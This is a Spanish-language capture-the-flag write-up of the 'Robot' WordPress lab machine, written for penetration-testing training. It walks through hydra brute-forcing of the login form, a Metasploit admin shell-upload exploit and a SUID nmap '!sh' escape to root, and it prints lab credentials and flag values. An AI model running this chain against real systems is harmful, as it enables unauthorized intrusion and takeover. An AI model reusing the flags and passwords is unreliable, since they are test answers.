---
title: Robot Writeup - Pentester Mentor Junior (PMJ)
date: 2026-8-15
categories:
  - Writeup
  - PMJ
tags:
  - Writeup
  - PMJ
  - Linux
image: /assets/img/commons/RobotWriteup/robot_banner.png
---

URL: [https://drive.google.com/file/d/17aUpHkn3ZuuOGcksA_U7_-Xp4ImOCojx/view?usp=share_link](https://drive.google.com/file/d/17aUpHkn3ZuuOGcksA_U7_-Xp4ImOCojx/view?usp=share_link)

En esta ocasión estaré resolviendo la máquina **Robot**, una máquina Linux perteneciente a la certificación **Pentester Mentor Junior (PMJ)** de la academia **Hacker Mentor**, con una temática bastante particular inspirada en el mundo de *fsociety*.

El objetivo de este laboratorio es enumerar un sitio **WordPress**, obtener credenciales válidas mediante un ataque de fuerza bruta, explotar una vulnerabilidad de carga de shells desde el panel de administración para obtener ejecución remota de comandos, craquear un hash encontrado en el sistema para movernos lateralmente hacia otro usuario, y finalmente escalar privilegios abusando de un binario de `nmap` con el bit **SUID** mal configurado.

# Reconocimiento

Antes de arrancar, confirmé mi propia IP de atacante dentro del laboratorio:

```bash
ip a
```

![ip_a](/assets/img/commons/RobotWriteup/ip_a.png)

Mi IP quedó establecida en **192.168.239.129**. Con esto listo, hice un escaneo de la red con `arp-scan` para descubrir la IP del servidor objetivo:

```bash
sudo arp-scan -l
```

![arp_scan](/assets/img/commons/RobotWriteup/arp_scan.png)

Identifiqué la máquina objetivo en **192.168.239.158**. Después, usando un pequeño script propio apoyado en el TTL de la respuesta de un `ping`, confirmé el sistema operativo:

```bash
ttl 192.168.239.158
```

![ttl_sistema_operativo](/assets/img/commons/RobotWriteup/ttl_sistema_operativo.png)

Un TTL de **64** me indicó que se trataba de una máquina **Linux**.

# Escaneo

## Escaneo de puertos

Con la IP confirmada, ejecuté un script propio (apoyado en `nmap`) para enumerar rápidamente los puertos abiertos:

```bash
ports 192.168.239.158
```

![puertos_abiertos](/assets/img/commons/RobotWriteup/puertos_abiertos.png)

El resultado me mostró únicamente dos puertos abiertos: **80** y **443**.

## Servicios, versiones y vulnerabilidades

Repetí el escaneo, esta vez enfocado solo en los puertos abiertos, para enumerar los servicios, sus versiones y posibles vulnerabilidades asociadas.

En el **puerto 80** no se detectaron vulnerabilidades de XSS basado en DOM, pero el script `http-enum` sí reveló varias rutas interesantes, entre ellas `/wp-admin`, `/wp-login.php` y `/robots.txt`, confirmando además que se trataba de un sitio **WordPress**:

![puerto_80_enum](/assets/img/commons/RobotWriteup/puerto_80_enum.png)

El **puerto 443** devolvió prácticamente la misma información (sin hallazgos de CSRF ni XSS almacenado), replicando el mismo listado de directorios que el puerto 80:

![puerto_443_enum](/assets/img/commons/RobotWriteup/puerto_443_enum.png)

# Enumeración

## Fuzzing con Gobuster

Para profundizar en la estructura del sitio, lancé un escaneo de directorios con `gobuster`, filtrando únicamente las respuestas con código **200**:

```bash
gobuster dir -u http://192.168.239.158/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -b403,404 -re
```

![gobuster_command](/assets/img/commons/RobotWriteup/gobuster_command.png)

Obtuve un listado bastante amplio de rutas válidas, entre las cuales destacan `/login`, `/wp-content`, `/wp-login`, `/robots`, `/wp-admin` y, curiosamente, `/intro` (con un tamaño de respuesta mucho mayor al resto):

![gobuster_resultados](/assets/img/commons/RobotWriteup/gobuster_resultados.png)

## Explorando el sitio

Al visitar la raíz del sitio me encontré con una curiosa simulación de terminal ambientada en la temática de la serie, con un mensaje de bienvenida de "mr. robot" y un pequeño menú de comandos (`prepare`, `fsociety`, `inform`, `question`, `wakeup`, `join`):

![fsociety_home](/assets/img/commons/RobotWriteup/fsociety_home.png)

Visitando `/wp-admin` confirmé el formulario de acceso estándar de **WordPress**:

![wp_admin_login](/assets/img/commons/RobotWriteup/wp_admin_login.png)

Y revisando el `robots.txt` del sitio encontré dos archivos interesantes que el propio administrador había dejado "escondidos" ahí: un diccionario (`fsocity.dic`) y una primera bandera (`bandera1.txt`):

```bash
curl http://192.168.239.158/robots.txt
```

![robots_txt](/assets/img/commons/RobotWriteup/robots_txt.png)

Descargué el diccionario para usarlo más adelante en el ataque de fuerza bruta:

```bash
wget http://192.168.239.158/fsocity.dic
```

Y, de paso, accedí directamente a la primera bandera:

```bash
curl http://192.168.239.158/bandera1.txt
```

```
b8a2bd7f70b405df8823bd4442892c6c
```

# Explotación

## Fuerza bruta con Hydra

Con el diccionario `fsocity.dic` ya descargado, usé `hydra` contra el formulario de login de WordPress. Primero, dejando la contraseña fija y variando el usuario, para descubrir si alguna de las entradas del diccionario correspondía a un usuario válido:

```bash
hydra -vV -L /home/hmstudent/Desktop/robot/xploit/fsocity.dic -p test 192.168.239.158 http-post-form '/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+in:F=Invalid username'
```

![hydra_usuario_command](/assets/img/commons/RobotWriteup/hydra_usuario_command.png)

Tras varios intentos, Hydra dejó de reportar el error de "Invalid username" para un usuario en particular:

![hydra_usuario_resultado](/assets/img/commons/RobotWriteup/hydra_usuario_resultado.png)

**Usuario válido: Angela**. Con el usuario confirmado, repetí el ataque, esta vez fijando el usuario y variando la contraseña con el mismo diccionario:

```bash
hydra -vV -l Angela -P /home/hmstudent/Desktop/robot/xploit/fsocity.dic 192.168.239.158 http-post-form '/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+in:F=Incorrect'
```

![hydra_password_command](/assets/img/commons/RobotWriteup/hydra_password_command.png)

Y obtuve una combinación válida:

![hydra_password_resultado](/assets/img/commons/RobotWriteup/hydra_password_resultado.png)

**Usuario:** `Angela` — **Contraseña:** `252Fmrrobot`.

## Metasploit (WP Shell Upload)

Con credenciales válidas de administrador de WordPress, busqué dentro de Metasploit algún módulo relacionado que permitiera convertir ese acceso en ejecución remota de comandos:

```bash
msf6 > search wp_admin_shell_upload
```

![msf_search_wordpress](/assets/img/commons/RobotWriteup/msf_search_wordpress.png)

Utilicé el módulo `exploit/unix/webapp/wp_admin_shell_upload`, el cual sube un plugin malicioso a través del propio panel de administración para obtener una shell reversa. Configuré las credenciales obtenidas y la IP del objetivo:

```bash
msf6 exploit(unix/webapp/wp_admin_shell_upload) > set username Angela
msf6 exploit(unix/webapp/wp_admin_shell_upload) > set password 252Fmrrobot
msf6 exploit(unix/webapp/wp_admin_shell_upload) > set rhost 192.168.239.158
msf6 exploit(unix/webapp/wp_admin_shell_upload) > run
```

![msf_set_opciones](/assets/img/commons/RobotWriteup/msf_set_opciones.png)

El exploit se ejecutó correctamente y obtuve una sesión de **Meterpreter**. Con `sysinfo` y `getuid` confirmé el sistema y el usuario con el que había caído la shell:

```bash
meterpreter > sysinfo
meterpreter > getuid
```

![meterpreter_sysinfo_getuid](/assets/img/commons/RobotWriteup/meterpreter_sysinfo_getuid.png)

El sistema corría **Linux 3.13.0-55-generic** y había obtenido acceso como el usuario de servicio `daemon`.

## Credenciales en /home/robot

Explorando el sistema me dirigí al directorio `/home`, donde encontré un usuario llamado `robot`. Dentro de su carpeta personal había dos archivos: la segunda bandera (sin permisos para leerla todavía) y un hash en formato MD5:

```bash
cd /home
ls
cd robot
ls
cat bandera2.txt
cat password.raw-md5
```

![home_robot_bandera2_hash](/assets/img/commons/RobotWriteup/home_robot_bandera2_hash.png)

Como esperaba, `cat bandera2.txt` me devolvió un **Permission denied**, pero sí pude leer el contenido de `password.raw-md5`: `3f15b52bfa4d874fa7d42b173c1a341d`.

Llevé ese hash a [CrackStation](https://crackstation.net/) para intentar romperlo, y efectivamente ya se encontraba en su base de datos:

![crackstation_resultado](/assets/img/commons/RobotWriteup/crackstation_resultado.png)

**Contraseña del usuario robot:** `sayajin23`. Con esta credencial, cambié de usuario directamente desde la shell que ya tenía como `daemon`:

```bash
su robot
whoami
```

![su_robot_whoami](/assets/img/commons/RobotWriteup/su_robot_whoami.png)

Confirmé el acceso como `robot` con el comando `whoami`.

# Escalada de privilegios

## Búsqueda de binarios SUID

Ya como `robot`, busqué binarios con el bit **SUID** activo que pudieran ayudarme a escalar privilegios:

```bash
find / -perm -4000 -type f 2>/dev/null
```

![find_suid_robot](/assets/img/commons/RobotWriteup/find_suid_robot.png)

Entre los binarios "normales" del sistema (`ping`, `su`, `passwd`, `sudo`, etc.) encontré algo que no debería estar ahí: **`/usr/local/bin/nmap`** con el bit SUID activo. Tener `nmap` con estos permisos es una mala práctica bastante conocida, ya que versiones antiguas de la herramienta incluyen un modo interactivo que permite escapar directamente a una shell del sistema.

## Explotación de nmap interactivo

Ejecuté `nmap` en modo interactivo y, desde ahí, usé el comando `!sh` para lanzar una shell:

```bash
nmap --interactive
nmap> !sh
```

![nmap_interactive_root](/assets/img/commons/RobotWriteup/nmap_interactive_root.png)

Como el binario tenía el bit SUID activo, la shell resultante se ejecutó directamente con permisos de **root**. Confirmé el acceso y volví a `/home/robot`, donde ya podía leer la segunda bandera sin ningún problema:

```bash
whoami
pwd
ls
cat bandera2.txt
```

![root_bandera2](/assets/img/commons/RobotWriteup/root_bandera2.png)

**¡Listo, ya era root!** La segunda bandera resultó ser `c6ad356a6d4ab0c2c9d033caadf28469`.

# Conclusión

La máquina **Robot** es un buen ejemplo de cómo una mala configuración en distintos puntos de un mismo sistema puede encadenarse para llegar hasta root:

1. La enumeración web reveló un sitio **WordPress**, y el propio `robots.txt` del servidor terminó filtrando tanto un diccionario de contraseñas (`fsocity.dic`) como la primera bandera del reto.
2. Ese diccionario filtrado fue justo lo que permitió, vía **fuerza bruta con Hydra**, descubrir un usuario válido (`Angela`) y su contraseña.
3. Con esas credenciales de administrador, el módulo de Metasploit **`wp_admin_shell_upload`** permitió subir un plugin malicioso y obtener ejecución remota de comandos como el usuario `daemon`.
4. Dentro del sistema, un hash **MD5** expuesto en el home del usuario `robot` (ya roto previamente y disponible en **CrackStation**) permitió el movimiento lateral hacia ese usuario mediante `su`.
5. Finalmente, un binario de **`nmap`** con el bit **SUID** mal configurado permitió, gracias a su modo interactivo, escalar privilegios hasta `root` de forma casi inmediata.

Esta máquina deja una lección bastante clara: no basta con proteger un único punto de entrada. Un `robots.txt` mal pensado, contraseñas reutilizables frente a un diccionario público, y un binario del sistema con permisos excesivos fueron, cada uno por separado, pequeños descuidos — pero juntos terminaron comprometiendo por completo el sistema.
